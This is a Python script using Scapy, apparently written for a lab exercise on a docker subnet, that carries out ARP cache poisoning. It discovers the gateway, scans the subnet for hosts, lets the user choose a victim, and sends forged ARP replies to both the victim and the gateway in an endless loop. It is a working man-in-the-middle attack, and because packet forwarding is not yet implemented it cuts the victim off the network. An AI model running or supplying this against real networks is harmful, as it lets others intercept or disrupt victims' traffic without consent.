from scapy.all import *
import time

# My MAC address:
my_mac = 'be:d6:4f:19:db:55' # To be removed when TODO 3 is done

#Discover the GAteways IP and MAC:
gateway_ip = conf.route.route("0.0.0.0") # This returns the interface, outgoing IP and the gateway IP.
ip = gateway_ip[2]

#We now use the discovered IP to get the MAC address of the gateway
#This function works by sending an ARP request to the gateways IP address. 
# The Gateway will respond with its MAC address.
def get_mac(ip):
    arp_request = ARP(pdst = ip)
    broadcast = Ether(dst = "ff:ff:ff:ff:ff:ff")
    answered = srp(broadcast/arp_request, timeout = 2, verbose = False)[0]
    # print(answered[0][1].hwsrc) #this will print the MAC address of the gateway
    return answered

# The MAC address of the gateway is stored in the mac variable
mac = get_mac(ip)

gateway = [ip, mac[0][1].hwsrc] #this will store the IP and MAC address of the gateway in a list called gateway
# print(gateway) #this will print the IP and MAC address of the gateway

"""
At this point, we have the gateway's IP and MAC address. We can now use this information to create ARP packets to poison the ARP cache of the victim and the gateway.
The IP is in the ip variable, and the MAC is returned by get_mac(ip), stored in mac variable.
We now will find the IP and MAC address of the victim. 
we do this using the get_victim_ip_and_mac function, which works in simmilar fasion to get_mac function.
"""

def get_victim_ip_and_mac(subnet="10.10.10.0/24"): # Here we use the subnet of the controlled docker environment
    arp_request = ARP(pdst = subnet) # Make a request to the subnet
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff") # Broadcast the request to all devices in the subnet
    answered = srp(broadcast/arp_request, timeout=2, verbose=False)
    hosts = []
    for sent, received in answered[0]:
        hosts.append({'ip': received.psrc, 'mac': received.hwsrc})
    return hosts # Store all IP and MACs in hosts and return it. 

#print(get_victim_ip_and_mac("10.10.10.0/24")) #this will print the IP and MAC address of the victim
victim = get_victim_ip_and_mac("10.10.10.0/24") #this will store the IP and MAC address of the victim in 'victim' variable.

# Filtering the victim variable so that it contains only the ip's of victims
filtered_victims = []
for i in victim:
    is_g = (i['ip'] == gateway[0])
    is_a = (i['mac'] == my_mac )
    if ((not is_g) and (not is_a)):
        filtered_victims.append(i) # If the IP and mac are not of the attacker or gateway respectively, add them. if not, remove them
victim = filtered_victims

print("Below are the IP addresses on the network, along with their MAC addresses. Please select one, by using a number from 1 to", len(victim))
print(victim)
a = int(input())
a = a - 1 # We do this to make indexing start at 0

"""
We will now use the data storred in gateway and victim variables to create the ARP packets.
We first create the Packet for the gateway, as it is the simplest to do (since there is 1 gateway)
"""

def create_packet(device):
    if (device == "gateway"):
        psrc = victim[a]['ip'] #the IP of the victim (for now we take the first victim in the list) 
        # TODO 2: make sure this IP is the victim you are targeting, on a true network there could be multiple devices, we need to make sure we are poisoning the right one (not ourselves for example)
        hwsrc = my_mac # This is the attackers MAC address, will change later to work on any computer, not just mine
        # TODO 3: make the code identify the attacker's MAC address automatically, so it works on any computer
        pdst = gateway[0] #the IP of the gateway
        hwdst = gateway[1] #the MAC of the gateway
    elif (device == "victim"):
        # TODO 4: Implement the case where the device is a victim
        psrc = gateway[0]
        # TODO 3: see def of TODO 3 in the if above
        hwsrc = my_mac
        pdst = victim[a]['ip']
        hwdst = victim[a]['mac'] 
    return (psrc, hwsrc, pdst, hwdst)
    
# Creating the packet for the gateway
ether = Ether(dst = gateway[1]) #this is the MAC of the gateway
gateway_ARP_packet = create_packet(device="gateway") #this will create the packet for the gateway
gateway_arp = ARP(op = 2, psrc=gateway_ARP_packet[0], hwsrc=gateway_ARP_packet[1], pdst=gateway_ARP_packet[2], hwdst=gateway_ARP_packet[3]) #this will create the ARP packet for the gateway
packet = ether/gateway_arp #this will create the final packet to be sent to the gateway
packet.show() # testing, to remove

# Creating the packet for the vitim
ether2 = Ether(dst = victim[a]['mac']) # This is them amc of the victim
victim_ARP_packet = create_packet(device="victim")
victim_arp = ARP(op = 2, psrc=victim_ARP_packet[0], hwsrc=victim_ARP_packet[1], pdst=victim_ARP_packet[2], hwdst=victim_ARP_packet[3])
packet2 = ether2/victim_arp
packet2.show()
# sys.stop() # This is here to stop the code from launching the attack, so that the contents of the attack can be examined before launching the attack

"""
We now implement the sending of the attack
TODO 5: Also implement packet forwarding, so that we don't act like a DoS.
"""

try:
    print("test")
    while (True):
        sendp(packet)
        sendp(packet2)
        time.sleep(1)
except KeyboardInterrupt:
    print("\nProgram stopped by user")

